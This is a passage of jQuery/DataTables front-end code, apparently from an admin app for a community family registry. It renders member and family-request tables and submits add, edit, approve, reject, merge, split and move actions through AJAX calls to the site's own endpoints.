  table = $('#dt_new_members').DataTable(
          {
            "bDestroy": true,
            "pageLength": 100,
            "scrollX": true,
            ajax: {
              type: 'POST',
              url: SITE_URL + "unity_tasks/lists_new_members",
              data: params,
            },
            oLanguage: {
              "sEmptyTable": "No New Family Members available currently!"
            },
            order: [[0, "asc"]],
            columns: [

              {"data": "id", visible: false},
              {"data": "file_name",
                render: function (data, type, row) {
                  buttons = '<img src ="' + row.file_name + '" width="50px;"/>';                  
                  return buttons;
                }
              },
              {"data": "pfc_no"},
              {"data": "first_name"},
              {"data": "middle_name"},
              {"data": "family_surname"},
              {"data": "relation"},
              {"data": "gender_name"},
              {"data": "marital_status"},
              {"data": "birthdate"},
              {"data": "blood_group"},
              {"data": "degree"},
              {"data": "study_detail"},
              {"data": "present_activity"},
              {"data": "mobile_no"},
              {"data": "send_sms_name"},
              {"data": "whatsapp_name"},
              {"data": "fil_name"},
              {"data": "fil_vatani"},
              {"data": "death_date"},
              {"data": "active"},
              {"data": "status"},
              {"data": "cdate",
                render: function (data, type, row) {
                  if (data != null)
                  {
                    var date = data.split("/");
                    var newDate = new Date(date[2], date[1], date[0]);

                    return '<span style="display: none;">' + newDate.getTime() + "</span>" + data;
                  }

                  return data;
                }
              },
              {"data": "udate",
                render: function (data, type, row) {
                  if (data != null)
                  {
                    var date = data.split("/");
                    var newDate = new Date(date[2], date[1], date[0]);

                    return '<span style="display: none;">' + newDate.getTime() + "</span>" + data;
                  }

                  return data;
                }
              },
              {"data": "Action",
                render: function (data, type, row) {
                  buttons = '';
                  if (row.actual_status == 0)
                  {
                      buttons = 
                            '<a class = "btn default btn-xs bg-purple" id="edit_new_member" href="' + SITE_URL + "unity_tasks/edit_member/" + row.pfc_no + "/" + row.id + '"><i class="fa fa-edit i_link" title="Edit Member"></i>Edit</a>' + '<br/>' +
                            '<a class = "btn default btn-xs bg-green" id="approve" data-type="member" data-id="' + row.id + '" >Approve</a>' + '<br/>' +
                            '<a class = "btn default btn-xs bg-red" id="reject" data-type="member" data-id="' + row.id + '" >Reject</a>';
                  }
                  
                  return buttons;
                }
              },
              {"data": "view",
                render: function (data, type, row) {
                  buttons = '<a class = "btn default btn-xs bg-green" id="view_family" href="' + SITE_URL + "unity_tasks/view_family/" + row.pfc_no + '" ><i class="fa fa-eye i_link" title="Family Details">View</i></a>';
                  return buttons;
                }
              },
            ]
          });
}

function get_merge_family()
{
  var ddlStatus = $('#ddlStatus').val();
  var buttons;
  var params =
          {
            'status': ddlStatus,
          };

  table = $('#dt_merge_family_requests').DataTable(
          {
            "bDestroy": true,
            "pageLength": 100,
            "scrollX": true,
            ajax: {
              type: 'POST',
              url: SITE_URL + "unity_tasks/lists_merge_family",
              data: params,
            },
            oLanguage: {
              "sEmptyTable": "No Merge Family requests available currently!"
            },
            order: [[0, "asc"]],
            columns: [

              {"data": "id", visible: false},
              {"data": "source_pfc"},
              {"data": "source_name"},
              {"data": "destination_pfc"},
              {"data": "destination_name"},
              {"data": "status"},
              {"data": "created_by_name"},
              {"data": "cdate",
                render: function (data, type, row) {
                  if (data != null)
                  {
                    var date = data.split("/");
                    var newDate = new Date(date[2], date[1], date[0]);

                    return '<span style="display: none;">' + newDate.getTime() + "</span>" + data;
                  }

                  return data;
                }
              },
              {"data": "udate",
                render: function (data, type, row) {
                  if (data != null)
                  {
                    var date = data.split("/");
                    var newDate = new Date(date[2], date[1], date[0]);

                    return '<span style="display: none;">' + newDate.getTime() + "</span>" + data;
                  }

                  return data;
                }
              },
              {"data": "Action",
                render: function (data, type, row) {
                  buttons = '';
                  if (row.actual_status == 0)
                  {
                      buttons = '<a class = "btn default btn-xs bg-green" id="approve" data-type="merge_family" data-id="' + row.id + '" >Approve</a>' + '<br/>' +
                            '<a class = "btn default btn-xs bg-red" id="reject" data-type="merge_family" data-id="' + row.id + '" >Reject</a>';
                  }
                  
                  return buttons;
                }
              },
              {"data": "view",
                render: function (data, type, row) {
                  buttons = '<a class = "btn default btn-xs bg-green" id="view_request" href="' + SITE_URL + "unity_tasks/view_merge_family/" + row.id + '" ><i class="fa fa-eye i_link" title="Merge Family">View</i></a>';
                  return buttons;
                }
              },
            ]
          });
}

function get_split_family()
{
  var ddlStatus = $('#ddlStatus').val();
  var buttons;
  var params =
          {
            'status': ddlStatus,
          };

  table = $('#dt_split_family_requests').DataTable(
          {
            "bDestroy": true,
            "pageLength": 100,
            "scrollX": true,
            ajax: {
              type: 'POST',
              url: SITE_URL + "unity_tasks/lists_split_family",
              data: params,
            },
            oLanguage: {
              "sEmptyTable": "No Split Family requests available currently!"
            },
            order: [[0, "asc"]],
            columns: [

              {"data": "id", visible: false},
              {"data": "pfc_no"},
              {"data": "name"},
              {"data": "status"},
              {"data": "new_pfc_no"},
              {"data": "created_by_name"},
              {"data": "cdate",
                render: function (data, type, row) {
                  if (data != null)
                  {
                    var date = data.split("/");
                    var newDate = new Date(date[2], date[1], date[0]);

                    return '<span style="display: none;">' + newDate.getTime() + "</span>" + data;
                  }

                  return data;
                }
              },
              {"data": "udate",
                render: function (data, type, row) {
                  if (data != null)
                  {
                    var date = data.split("/");
                    var newDate = new Date(date[2], date[1], date[0]);

                    return '<span style="display: none;">' + newDate.getTime() + "</span>" + data;
                  }

                  return data;
                }
              },
              {"data": "Action",
                render: function (data, type, row) {
                  buttons = '';
                  if (row.actual_status == 0)
                  {
                      buttons = '<a class = "btn default btn-xs bg-green" id="approve" data-type="split_family" data-id="' + row.id + '" >Approve</a>' + '<br/>' +
                            '<a class = "btn default btn-xs bg-red" id="reject" data-type="split_family" data-id="' + row.id + '" >Reject</a>';
                  }
                  
                  return buttons;
                }
              },
              {"data": "view",
                render: function (data, type, row) {
                  buttons = '<a class = "btn default btn-xs bg-green" id="view_request" href="' + SITE_URL + "unity_tasks/view_split_family/" + row.id + '" ><i class="fa fa-eye i_link" title="Split Family"></i> View</a>';
                  buttons += ' ' + '<a class = "btn default btn-xs bg-purple" id="edit_request" href="' + SITE_URL + "unity_tasks/edit_split_family/" + row.id + '" ><i class="fa fa-edit i_link" title="Split Family"></i> Edit</a>';
                  return buttons;
                }
              },
            ]
          });
}

$('#frm_edit_split_family').on('submit', function (event)
{
  event.preventDefault();

  if (confirm('Are you sure you want to update details?'))
  {
    var arr_ids = [];
    $('.ids').each(function(){
      arr_ids.push(this.value);
    });

    var arr_relations = [];
    $('.relation').each(function(){
      arr_relations.push(this.value);
    });

    if (arr_relations.indexOf('Self') === -1)
    {
      alert('Please select atleast one member relation as Self.');
      return;
    }

    var arr_mnames = [];
    $('.mname').each(function(){
      arr_mnames.push($(this).val());
    });

    if (arr_mnames.indexOf('Head') === -1)
    {
      alert('Mobile Number of the Head is required.');
      return;
    }

    $("#page_loader").addClass("show");
    $("#page_loader").removeClass("hide");

    var formData = new FormData(this);
    formData.append("member_ids", arr_ids);

    for(var i = 0; i < arr_ids.length; i++)
    {
      var relation_name = "ddlRelationWithHead" + arr_ids[i];
      formData.append(relation_name, $('#' + relation_name).val());

      var order_name = "ddlOrder" + arr_ids[i];
      formData.append(order_name, $('#' + order_name).val());
    }

    $.ajax(
            {
              method: 'POST',
              url: SITE_URL + "unity_tasks/save_split_family_new",
              data: formData,
              processData: false,
              contentType: false,
              cache: false,
              dataType: 'json'
            })
            .done(function (response)
            {
              try
              {
                $("#page_loader").addClass("hide");
                $("#page_loader").removeClass("show");

                var status = response.status;
                var message = response.message;

                if (status == true)
                {
                  notify_user("success", "Success", message);
                  window.location = SITE_URL + "unity_tasks/split_family";

                } else {
                  notify_user("error", "Error", message);
                }
              } catch (e)
              {
                var message = "Exception while request. Please try again." + e;
                notify_user("error", "Error", message);
              }
            });
  }
});

$(document).on("click", "#approve", function ()
{
  var id = $(this).attr("data-id");
  var type = $(this).attr("data-type");

  var change_status_url = "";
  if (type == 'merge_family')
    change_status_url = "change_status_merge_family";
  else if (type == 'split_family')
    change_status_url = "change_status_split_family";
  else if (type == 'family')
    change_status_url = "change_status_family";
  else if (type == 'member')
    change_status_url = "change_status_member";

  if (change_status_url == "")
    return;

  if (confirm('Are you sure you want to approve the task?'))
  {
    $("#page_loader").addClass("show");
    $("#page_loader").removeClass("hide");

    var params =
            {
              'id': id,
              'status': '1'
            };
    $.ajax(
            {
              type: "POST",
              url: SITE_URL + "unity_tasks/" + change_status_url,
              data: params,
              cache: false,
              dataType: 'json',
              success: function (response)
              {
                try
                {
                    $("#page_loader").addClass("hide");
                    $("#page_loader").removeClass("show");

                    var status = response.status;
                    var message = response.message;

                    if (status == true)
                    {
                      notify_user("success", "Success", response.message);
                      location.reload();
                    } 
                    else 
                    {
                      notify_user("error", "Error", response.message);
                    }
                } catch (e)
                {
                  var message = "Exception while request. Please try again." + e;
                  notify_user("error", "Error", message);
                }
              }
            });
  }
});

$(document).on("click", "#reject", function ()
{
  if (confirm('Are you sure you want to reject the task?'))
  {
    var id = $(this).attr("data-id");
    var type = $(this).attr("data-type");

    $('#txt_id').val(id);
    $('#txt_type').val(type);
    
    $('#add_reject_reason').modal({backdrop: 'static', keyboard: false});
  }
});

$('#frm_rejectreason').on('submit', function (event)
{
  event.preventDefault();

  var id = $('#txt_id').val();
  var type = $('#txt_type').val();

  var reason = $('#ddlReason').val();

  var change_status_url = "";
  if (type == 'merge_family')
    change_status_url = "change_status_merge_family";
  else if (type == 'split_family')
    change_status_url = "change_status_split_family";
  else if (type == 'family')
    change_status_url = "change_status_family";
  else if (type == 'member')
    change_status_url = "change_status_member";

  if (change_status_url == "")
    return;

  $("#page_loader").addClass("show");
  $("#page_loader").removeClass("hide");

  var params =
          {
            'id': id,
            'status': '2',
            'reason': reason
          };
  $.ajax(
          {
            type: "POST",
            url: SITE_URL + "unity_tasks/" + change_status_url,
            data: params,
            cache: false,
            dataType: 'json',
            success: function (response)
            {
              try
              {
                  $("#page_loader").addClass("hide");
                  $("#page_loader").removeClass("show");

                  var status = response.status;
                  var message = response.message;

                  if (status == true)
                  {
                    notify_user("success", "Success", response.message);
                    location.reload();
                  } 
                  else 
                  {
                    notify_user("error", "Error", response.message);
                  }
              } catch (e)
              {
                var message = "Exception while request. Please try again." + e;
                notify_user("error", "Error", message);
              }
            }
          });
});

$('#frm_add_member').on('submit', function (event)
{
  event.preventDefault();

  if (confirm('Are you sure you want to do request for adding new member?'))
  {    
    var pfc_no = $('#pfc_no').val();
    
    var isChecked = $('#cbNoMobile').is(':checked');    
    if (!isChecked)
    {
      if ($('#txtMobileNumber').val().trim() == '')
      {
        alert('Mobile Number is required.');
        return;
      }
    }

    $("#page_loader").addClass("show");
    $("#page_loader").removeClass("hide");

    var formData = new FormData();
    formData.append("pfc_no", $('#pfc_no').val());
    formData.append("txtFirstName", $('#txtFirstName').val());
    formData.append("txtMiddleName", $('#txtMiddleName').val());
    formData.append("txtFamilySurname", $('#txtFamilySurname').val());
    formData.append("ddlRelationWithHead", $('#ddlRelationWithHead').val());
    formData.append("ddlMaritalStatus", $('#ddlMaritalStatus').val());
    formData.append("ddlBloodGroup", $('#ddlBloodGroup').val());
    formData.append("ddlDegree", $('#ddlDegree').val());
    formData.append("txtStudyDetail", $('#txtStudyDetail').val());
    formData.append("txtBirthDate", $('#txtBirthDate').val());
    formData.append("txtMobileNumber", $('#txtMobileNumber').val());
    formData.append("ddlMobileSendSms", $('#ddlMobileSendSms').val());
    formData.append("ddlMobileWhatsapp", $('#ddlMobileWhatsapp').val());
    formData.append("ddlGender", $('#ddlGender').val());
    formData.append("txtPresentActivity", $('#txtPresentActivity').val());
    formData.append("txtFILName", $('#txtFILName').val());
    formData.append("txtFILVatani", $('#txtFILVatani').val());
    formData.append("ddlActive", $('#ddlActive').val());
    formData.append("ddlOrder", $('#ddlOrder').val());
    formData.append("uploadFile", $('#uploadFile')[0].files[0]);

    $.ajax(
            {
              method: 'POST',
              url: SITE_URL + "unity_family/save_new_member",
              data: formData,
              processData: false,
              contentType: false,
              cache: false,
              dataType: 'json'
            })
            .done(function (response)
            {
              try
              {
                $("#page_loader").addClass("hide");
                $("#page_loader").removeClass("show");

                var status = response.status;
                var message = response.message;

                if (status == true)
                {
                  notify_user("success", "Success", message);
                  if (confirm("Do you want to submit your application or continue with other changes? Press OK to submit and cancel to continue with other changes."))
                  {
                    call_final_submit();
                  }
                  else
                  {
                    window.location = SITE_URL + "unity_family/edit_family/" + pfc_no; 
                  }
                } else {
                  notify_user("error", "Error", message);
                  window.location = SITE_URL + "unity_family/families";
                }
              } catch (e)
              {
                var message = "Exception while request. Please try again." + e;
                notify_user("error", "Error", message);
              }
            });
  }
});

function read_table_data(table_name, column)
{
    var table_data = "";  
    var row_started = true;  
    
    var row_count = 0;
    var total_col = $("#" + table_name + " > thead > tr > th").length;

    $('#' + table_name + ' > tbody > tr').each(function() 
    {
      row_count++;
      if (row_count == 1)
        return;
          
      var col_count = 0;
      $('td', this).each(function () {

        col_count++;
        if (col_count == column)
          return;

        if (col_count == total_col)
          return false;

        if (row_started == true) 
        {  
            table_data += $(this).text();  
            row_started = false;  
        }  
        else  
        {
            table_data += "|" + $(this).text();
        }
      });

      table_data += "\n";  
      row_started = true;

    });

    return table_data;
}

$('#frm_add_family').on('submit', function (event)
{
  event.preventDefault();

  if (confirm('Are you sure you want to do request for adding new family?'))
  {
    var arr_mnames = [];
    $('.mname').each(function(){
      arr_mnames.push($(this).text());
    });

    if (arr_mnames.indexOf('Head') === -1)
    {
      alert('Mobile Number of the Head is required.');
      return;
    }

    var member_data = read_table_data("dt_new_members", 1);
    if (member_data == '')
    {
      alert('Atleast One Family Member is required.');
      return;
    }

    var arr_relations = [];
    $('.relation').each(function(){
      arr_relations.push($(this).text());
    });

    if (arr_relations.indexOf('Self') === -1)
    {
      alert('Please select atleast one member relation as Self.');
      return;
    }

    var arr_active = [];
    $('.is_active').each(function(){
      arr_active.push($(this).text());
    });

    if (arr_active.indexOf('1') === -1)
    {
      alert('Please select atleast one member as Active.');
      return;
    }

    $("#page_loader").addClass("show");
    $("#page_loader").removeClass("hide");

    var formData = new FormData();
    formData.append("txtFirstName", $('#txtFirstName').val());
    formData.append("txtMiddleName", $('#txtMiddleName').val());
    formData.append("txtGrandFatherName", $('#txtGrandFatherName').val());
    formData.append("txtFamilySurname", $('#txtFamilySurname').val());
    formData.append("txtPostalSurname", $('#txtPostalSurname').val());
    formData.append("ddlVatani", $('#ddlVatani').val());
    formData.append("ddlSampraday", $('#ddlSampraday').val());
    formData.append("ddlGachchh", $('#ddlGachchh').val());
    formData.append("txtAddress1", $('#txtAddress1').val());
    formData.append("txtAddress2", $('#txtAddress2').val());
    formData.append("txtAddress3", $('#txtAddress3').val());
    formData.append("txtSubCity", $('#txtSubCity').val());
    formData.append("txtCity", $('#txtCity').val());
    formData.append("txtState", $('#txtState').val());
    formData.append("txtCountry", $('#txtCountry').val());
    formData.append("txtPincode", $('#txtPincode').val());

    formData.append("landline_data", read_table_data("dt_new_landline_nos", 0));
    formData.append("mobile_data", read_table_data("dt_new_mobile_nos", 0));
    formData.append("email_data", read_table_data("dt_new_emails", 0));
    formData.append("member_data", read_table_data("dt_new_members", 1));

    var total_row = $("#dt_new_members > tbody > tr").length;
    for (var i=1; i<total_row; i++)
    {
      formData.append("file" + i, $('#file' + i).data("file"));
    }

    $.ajax(
            {
              method: 'POST',
              url: SITE_URL + "unity_family/save_new_family",
              data: formData,
              processData: false,
              contentType: false,
              cache: false,
              dataType: 'json'
            })
            .done(function (response)
            {
              try
              {
                $("#page_loader").addClass("hide");
                $("#page_loader").removeClass("show");

                var status = response.status;
                var message = response.message;

                if (status == true)
                {
                  notify_user("success", "Success", message);
                  window.location = SITE_URL + "unity_family/families";

                } else {
                  notify_user("error", "Error", message);
                }
              } catch (e)
              {
                var message = "Exception while request. Please try again." + e;
                notify_user("error", "Error", message);
              }
            });
  }
});

$('#frm_edit_family').on('submit', function (event)
{
  event.preventDefault();

  if (confirm('Are you sure you want to do request for updating family details?'))
  {    
    var pfc_no = $('#pfc_no').val();

    var arr_mnames = [];
    $('.mname').each(function(){
      arr_mnames.push($(this).val());
    });

    if (arr_mnames.indexOf('Head') === -1)
    {
      alert('Mobile Number of the Head is required.');
      return;
    }

    $("#page_loader").addClass("show");
    $("#page_loader").removeClass("hide");

    var formData = new FormData(this);

    $.ajax(
            {
              method: 'POST',
              url: SITE_URL + "unity_family/save_family",
              data: formData,
              processData: false,
              contentType: false,
              cache: false,
              dataType: 'json'
            })
            .done(function (response)
            {
              try
              {
                $("#page_loader").addClass("hide");
                $("#page_loader").removeClass("show");

                var status = response.status;
                var message = response.message;

                if (status == true)
                {
                  notify_user("success", "Success", message);
                  if (confirm("Do you want to submit your application or continue with other changes? Press OK to submit and cancel to continue with other changes."))
                  {
                    call_final_submit();
                  }
                  else
                  {
                    location.reload();
                  }
                } else {
                  notify_user("error", "Error", message);
                  window.location = SITE_URL + "unity_family/families";
                }
              } catch (e)
              {
                var message = "Exception while request. Please try again." + e;
                notify_user("error", "Error", message);
              }
            });
  }
});

function show_mobile_number(txtMobileNumber, ddlMobileSendSms, ddlMobileWhatsapp)
{
  var isChecked = $('#cbNoMobile').is(':checked');
  if (isChecked)
  {
    $('#' + txtMobileNumber).val('');
    $('#' + ddlMobileSendSms).val(0);
    $('#' + ddlMobileWhatsapp).val(0);

    $('#' + txtMobileNumber).attr('disabled', 'disabled');
    $('#' + ddlMobileSendSms).attr('disabled', 'disabled');
    $('#' + ddlMobileWhatsapp).attr('disabled', 'disabled');
  }
  else
  {
    $('#' + txtMobileNumber).removeAttr('disabled');
    $('#' + ddlMobileSendSms).removeAttr('disabled');
    $('#' + ddlMobileWhatsapp).removeAttr('disabled');
  }
}

$('#frm_edit_member').on('submit', function (event)
{
  event.preventDefault();

  if (confirm('Are you sure you want to do request for updating member details?'))
  {    
    var pfc_no = $('#pfc_no').val();

    var isChecked = $('#cbNoMobile').is(':checked');    
    if (!isChecked)
    {
      if ($('#txtMobileNumber').val().trim() == '')
      {
        alert('Mobile Number is required.');
        return;
      }
    }

    $("#page_loader").addClass("show");
    $("#page_loader").removeClass("hide");

    var formData = new FormData(this);

    $.ajax(
            {
              method: 'POST',
              url: SITE_URL + "unity_family/save_member",
              data: formData,
              processData: false,
              contentType: false,
              cache: false,
              dataType: 'json'
            })
            .done(function (response)
            {
              try
              {
                $("#page_loader").addClass("hide");
                $("#page_loader").removeClass("show");

                var status = response.status;
                var message = response.message;

                if (status == true)
                {
                  notify_user("success", "Success", message);
                  if (confirm("Do you want to submit your application or continue with other changes? Press OK to submit and cancel to continue with other changes."))
                  {
                    call_final_submit();
                  }
                  else
                  {
                    window.location = SITE_URL + "unity_family/edit_family/" + pfc_no; 
                  }
                } else {
                  notify_user("error", "Error", message);
                  window.location = SITE_URL + "unity_family/edit_family/" + pfc_no; 
                }
              } catch (e)
              {
                var message = "Exception while request. Please try again." + e;
                notify_user("error", "Error", message);
              }
            });
  }
});

function get_source_family_members()
{
  var pfc_no = $('#ddlSourcePFC').val();
  var buttons;
  var params =
          {
            'pfc_no': pfc_no,
          };

  table = $('#dt_source_members').DataTable(
          {
            "autoWidth": false,
            "paging": false,
            "searching": false,
            "info": false,
            "bDestroy": true,
            ajax: {
              type: 'POST',
              url: SITE_URL + "unity_family/get_family_members",
              data: params,
            },
            oLanguage: {
              "sEmptyTable": "No family members available currently!"
            },
            order: [[0, "asc"]],
            columns: [

              {"data": "id", visible: false},
              {"data": "first_name",
                render: function (data, type, row) {                  
                  return row.first_name + " " + row.middle_name + " " + row.family_surname;
                }
              },
              {"data": "relation"},
              {"data": "gender_name"},
              {"data": "mobile_no"},
              {"data": "active"},
            ]
          });
}

function get_destination_family_members()
{
  var src_pfc_no = $('#ddlSourcePFC').val();
  var pfc_no = $('#ddlDestPFC').val();

  if (src_pfc_no == pfc_no)
  {
    alert("Source and Destination PFC should be different.");
    $('#dt_destination_members tbody').empty();
    return;
  }

  var buttons;
  var params =
          {
            'pfc_no': pfc_no,
          };

  table = $('#dt_destination_members').DataTable(
          {
            "autoWidth": false,
            "paging": false,
            "searching": false,
            "info": false,
            "bDestroy": true,
            ajax: {
              type: 'POST',
              url: SITE_URL + "unity_family/get_family_members",
              data: params,
            },
            oLanguage: {
              "sEmptyTable": "No family members available currently!"
            },
            order: [[0, "asc"]],
            columns: [
              {"data": "id", visible: false},
              {"data": "first_name",
                render: function (data, type, row) {                  
                  return row.first_name + " " + row.middle_name + " " + row.family_surname;
                }
              },
              {"data": "relation"},
              {"data": "gender_name"},
              {"data": "mobile_no"},
              {"data": "active"},
            ]
          });
}

function get_split_family_members()
{
  var pfc_no = $('#ddlPFC').val();
  var buttons;
  var params =
          {
            'pfc_no': pfc_no,
          };

  table = $('#dt_members').DataTable(
          {
            "autoWidth": false,
            "paging": false,
            "searching": false,
            "info": false,
            "bDestroy": true,
            "ordering":false,
            ajax: {
              type: 'POST',
              url: SITE_URL + "unity_family/get_family_members",
              data: params,
            },
            oLanguage: {
              "sEmptyTable": "No family members available currently!"
            },
            order: [[0, "asc"]],
            columns: [
              {"data": "id",
               className: 'dt-body-center',
                render: function (data, type, row) {                  
                  return '<input type="checkbox" name="id[]" value="' + $('<div/>').text(data).html() + '">';
                }
              },
              {"data": "id", visible: false},
              {"data": "first_name",
                render: function (data, type, row) {                  
                  return row.first_name + " " + row.middle_name + " " + row.family_surname;
                }
              },
              {"data": "relation"},
              {"data": "gender_name"},
              {"data": "mobile_no"},
              {"data": "active"},
            ]
          });
}

function get_move_family_members()
{
  var pfc_no = $('#ddlSourcePFC').val();
  var buttons;
  var params =
          {
            'pfc_no': pfc_no,
          };

  table = $('#dt_move_members').DataTable(
          {
            "autoWidth": false,
            "paging": false,
            "searching": false,
            "info": false,
            "bDestroy": true,
            "ordering":false,
            ajax: {
              type: 'POST',
              url: SITE_URL + "unity_family/get_family_members",
              data: params,
            },
            oLanguage: {
              "sEmptyTable": "No family members available currently!"
            },
            order: [[0, "asc"]],
            columns: [
              {"data": "id",
               className: 'dt-body-center',
                render: function (data, type, row) {                  
                  return '<input type="checkbox" name="id[]" value="' + $('<div/>').text(data).html() + '">';
                }
              },
              {"data": "id", visible: false},
              {"data": "first_name",
                render: function (data, type, row) {                  
                  return row.first_name + " " + row.middle_name + " " + row.family_surname;
                }
              },
              {"data": "relation"},
              {"data": "gender_name"},
              {"data": "mobile_no"},
              {"data": "active"},
            ]
          });
}

$('#select_all').on('click', function(){
  // Check/uncheck all checkboxes in the table
  var rows = table.rows({ 'search': 'applied' }).nodes();
  $('input[type="checkbox"]', rows).prop('checked', this.checked);
});

  // Handle click on checkbox to set state of "Select all" control
$('#dt_members tbody').on('change', 'input[type="checkbox"]', function(){
  // If checkbox is not checked
  if(!this.checked){
    var el = $('#select_all').get(0);
    // If "Select all" control is checked and has 'indeterminate' property
    if(el && el.checked && ('indeterminate' in el)){
      // Set visual state of "Select all" control 
      // as 'indeterminate'
      el.indeterminate = true;
    }
  }
  
});

function get_head_details()
{
  var ddlFirstName = $('#ddlFirstName').val();
  var middle_name = $('#ddlMiddleName option[value=' + ddlFirstName + ']').text();
  var family_surname = $('#ddlFamilySurname option[value=' + ddlFirstName + ']').text();

  $('#txtMiddleName').val(middle_name);
  $('#txtFamilySurname').val(family_surname);
  $('#ddlRelationWithHead' + ddlFirstName).val('Self');

  var mobile_name = $('#mobile_name option[value=' + ddlFirstName + ']').text();
  var mobile_no = $('#mobile_number option[value=' + ddlFirstName + ']').text();
  var mobile_send_sms = $('#mobile_send_sms option[value=' + ddlFirstName + ']').text();
  var mobile_whatsapp = $('#mobile_whatsapp option[value=' + ddlFirstName + ']').text();

  if (mobile_name == '' || mobile_no == '')
    return;

  var rowCount = $('#dt_new_mobile_nos > tbody > tr').length;

  if (rowCount > 1)
  {
    $('#dt_new_mobile_nos > tbody > tr').eq(rowCount - 1).remove();
    rowCount -= 1;
  }

  $('#dt_new_mobile_nos > tbody > tr').eq(rowCount - 1).after(
      '<tr>' + 
      '<td class="mname">' + mobile_name + '</td>' + 
      '<td>' + mobile_no + '</td>' +
      '<td>' + mobile_send_sms + '</td>' +
      '<td>' + mobile_whatsapp + '</td>' +
      '<td><a class = "btn btn-xs bg-red" id="del_row"><i class="fa fa-trash i_link"></i> Delete</a></td>' +
      '</tr>'); 
}

$('#frm_split_family').on('submit', function (event)
{
  event.preventDefault();

  var pfc_no = $('#ddlPFC').val();

  var selected_ids = new Array(); 
  $("input[name='id[]']:checked").each(function () {
     selected_ids.push($(this).val());
  });

  if (selected_ids.length == 0)
  {
    alert('Please select atleat one member to split.');
    return;
  }

  var ids = selected_ids.toString().replaceAll(",", "|");

  if (confirm('Are you sure you want to split ' + pfc_no + ' ?'))
  {    
    var params =
            {
              'pfc_no': pfc_no
            };
     $.ajax(
            {
              method: 'POST',
              url: SITE_URL + "unity_family/check_for_pfc",
              data: params,
              cache: false,
              dataType: 'json'
            })
            .done(function (response)
            {
              try
              {
                var status = response.status;
                var message = response.message;
                if (status == true)
                {
                  window.location = SITE_URL + "unity_family/add_split_family/" + pfc_no + "/" + encodeURIComponent(ids);
                } else {
                  notify_user("error", "Error", message);
                }
              } catch (e)
              {
                var message = "Exception while request. Please try again." + e;
                notify_user("error", "Error", message);
              }
            });
  }
});

$('#frm_merge_family').on('submit', function (event)
{
  event.preventDefault();

  var src_pfc_no = $('#ddlSourcePFC').val();
  var dest_pfc_no = $('#ddlDestPFC').val();

  if (confirm('Are you sure you want to merge ' + src_pfc_no + ' to ' + dest_pfc_no + ' ?'))
  {    
    var params =
            {
              'src_pfc_no': src_pfc_no,
              'dest_pfc_no': dest_pfc_no,
            };
    $.ajax(
            {
              method: 'POST',
              url: SITE_URL + "unity_family/check_for_merge_pfc",
              data: params,
              cache: false,
              dataType: 'json'
            })
            .done(function (response)
            {
              try
              {
                var status = response.status;
                var message = response.message;

                if (status == true)
                {
                  window.location = SITE_URL + "unity_family/add_merge_family/" + src_pfc_no + "/" + dest_pfc_no;
                } else {
                  notify_user("error", "Error", message);
                }
              } catch (e)
              {
                var message = "Exception while request. Please try again." + e;
                notify_user("error", "Error", message);
              }
            });
  }
});

$('#frm_move_family_members').on('submit', function (event)
{
  event.preventDefault();

  var src_pfc_no = $('#ddlSourcePFC').val();
  var dest_pfc_no = $('#ddlDestPFC').val();

  var selected_ids = new Array(); 
  $("input[name='id[]']:checked").each(function () {
     selected_ids.push($(this).val());
  });

  if (src_pfc_no == '')
  {
    alert('Please select source PFC No.');
    return;
  }

  if (dest_pfc_no == '')
  {
    alert('Please select destination PFC No.');
    return;
  }

  if (selected_ids.length == 0)
  {
    alert('Please select atleat one member to move.');
    return;
  }

  var ids = selected_ids.toString().replace(",", "|");

  if (confirm('Are you sure you want to move selected family members of ' + src_pfc_no + ' to ' + dest_pfc_no + ' ?'))
  {    
    var params =
            {
              'src_pfc_no': src_pfc_no,
              'dest_pfc_no': dest_pfc_no,
            };
    $.ajax(
            {
              method: 'POST',
              url: SITE_URL + "unity_family/check_for_merge_pfc",
              data: params,
              cache: false,
              dataType: 'json'
            })
            .done(function (response)
            {
              try
              {
                var status = response.status;
                var message = response.message;

                if (status == true)
                {
                  window.location = SITE_URL + "unity_family/add_move_family_members/" + src_pfc_no + "/" + dest_pfc_no + "/" + encodeURIComponent(ids);
                } else {
                  notify_user("error", "Error", message);
                }
              } catch (e)
              {
                var message = "Exception while request. Please try again." + e;
                notify_user("error", "Error", message);
              }
            });
  }
});

function update_orders(element)
{
  var arr_ids = [];
  $('.ids').each(function()
  {
    arr_ids.push(this.value);
  });

  var arr_names = [];
  $('.names').each(function()
  {
    arr_names.push(this.value);
  });

  var arr_orders = [];
  $('.display_orders').each(function()
  {
    arr_orders.push(this.value);
  });

  var id = $(element).attr("data-id");
  var name = $(element).text();

  var display_order = parseInt($(element).val());

  var params =
          {
            'ids': arr_ids.toString(),
            'names': arr_names.toString(),
            'display_orders': arr_orders.toString(),
            'id': id,
            'name': name,
            'display_order': display_order,
          };
  $.ajax(
          {
            method: 'POST',
            url: SITE_URL + "unity_family/update_orders",
            data: params,
            cache: false,
            dataType: 'json'
          })
          .done(function (response)
          {
            try
            {
              var status = response.status;

              if (status == true)
              {
                var member_orders = response.member_orders;
                var display_orders = "";

                var cnt = 0;
                $.each(member_orders, function (index, member_order) 
                {
                  var select_name = '#ddlOrder' + member_order.id;
                  var selected = '';

                  if (member_order.display_order - 1 == 0)
                    selected = 'selected="selected"';

                  $(select_name).empty();
                  $(select_name).append('<option value="-1">Select Order</option>');
                  $(select_name).append('<option value="0" ' + selected + ' ></option>');
                  
                  $.each(member_orders, function (index, order) 
                  {
                    var selected = '';

                    if (member_order.display_order - 1 == order.display_order)
                      selected = 'selected="selected"';

                    $(select_name).append('<option value = "' + order.display_order + '"' + selected + '>' + order.name + '</option>');
                  });

                  if (cnt > 0)
                    display_orders += ",";

                  display_orders += member_order.display_order;

                  cnt++;
                });

                $('#display_orders').val(display_orders);
              } 
              else 
              {
                notify_user("error", "Error", message);
              }
            } catch (e)
            {
              var message = "Exception while request. Please try again." + e;
              notify_user("error", "Error", message);
            }
          });
}

$('#frm_add_merge_family').on('submit', function (event)
{
  event.preventDefault();

  if (confirm('Are you sure you want to do request for merge family?'))
  {    
    $("#page_loader").addClass("show");
    $("#page_loader").removeClass("hide");

    var formData = new FormData(this);

    $.ajax(
            {
              method: 'POST',
              url: SITE_URL + "unity_family/save_merge_family",
              data: formData,
              processData: false,
              contentType: false,
              cache: false,
              dataType: 'json'
            })
            .done(function (response)
            {
              try
              {
                $("#page_loader").addClass("hide");
                $("#page_loader").removeClass("show");

                var status = response.status;
                var message = response.message;

                if (status == true)
                {
                  notify_user("success", "Success", message);
                  window.location = SITE_URL + "unity_family";

                } else {
                  notify_user("error", "Error", message);
                }
